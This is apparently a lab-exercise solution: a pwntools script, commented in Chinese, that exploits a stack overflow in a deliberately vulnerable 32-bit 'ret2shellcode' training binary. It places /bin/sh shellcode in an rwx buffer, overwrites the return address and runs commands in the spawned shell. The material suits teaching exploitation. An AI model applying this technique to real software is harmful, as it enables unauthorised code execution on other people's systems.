#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - ret2shellcode
目标程序：ret2shellcode (32位, 防护几乎为零)
漏洞：main() 中 gets() 栈溢出；程序用 mprotect 将 bss 段的 buf2 所在页
      设为 rwx，并通过 strncpy(buf2, src, 0x64) 把输入前 100 字节复制到 buf2。
利用：
  1. 在输入起始处放置 shellcode（会被 strncpy 复制到 rwx 的 buf2）；
  2. 继续填充至覆盖 main 返回地址；
  3. 把返回地址覆盖为 buf2 的地址，劫持控制流执行 shellcode。
偏移：gdb + cyclic 测得返回地址偏移为 0x70。
buf2：0x0804a080（No PIE，固定；程序也会打印其地址）。
"""
from pwn import *
import re

context(arch='i386', os='linux', log_level='info')
elf = ELF('./ret2shellcode')

offset = 0x74   # src @ ebp-0x70，保存返回地址 @ ebp+4
buf2   = elf.symbols['buf2']   # No PIE，地址固定；程序运行时也会打印该地址

io = process('./ret2shellcode')
data = io.recvuntil(b'bye bye ~', timeout=3)
# 解析程序泄露的 buf2 地址（与 ELF 中的固定地址一致）
m = re.search(rb'0x([0-9a-fA-F]+)', data)
if m:
    buf2 = int(m.group(1), 16)
log.info('buf2 = %#x', buf2)

shellcode = asm(shellcraft.i386.linux.sh())   # 约 44 字节
payload   = shellcode.ljust(100, b'\x90')     # strncpy 仅复制前 0x64=100 字节
payload  += b'A' * (offset - 100)             # 填充到返回地址
payload  += p32(buf2)                         # 返回到 buf2 执行 shellcode
io.sendline(payload)

io.sendline(b'id')
io.sendline(b'echo ===PWNED_ret2shellcode===')
io.sendline(b'exit')
print(io.recvall(timeout=8).decode(errors='ignore'))
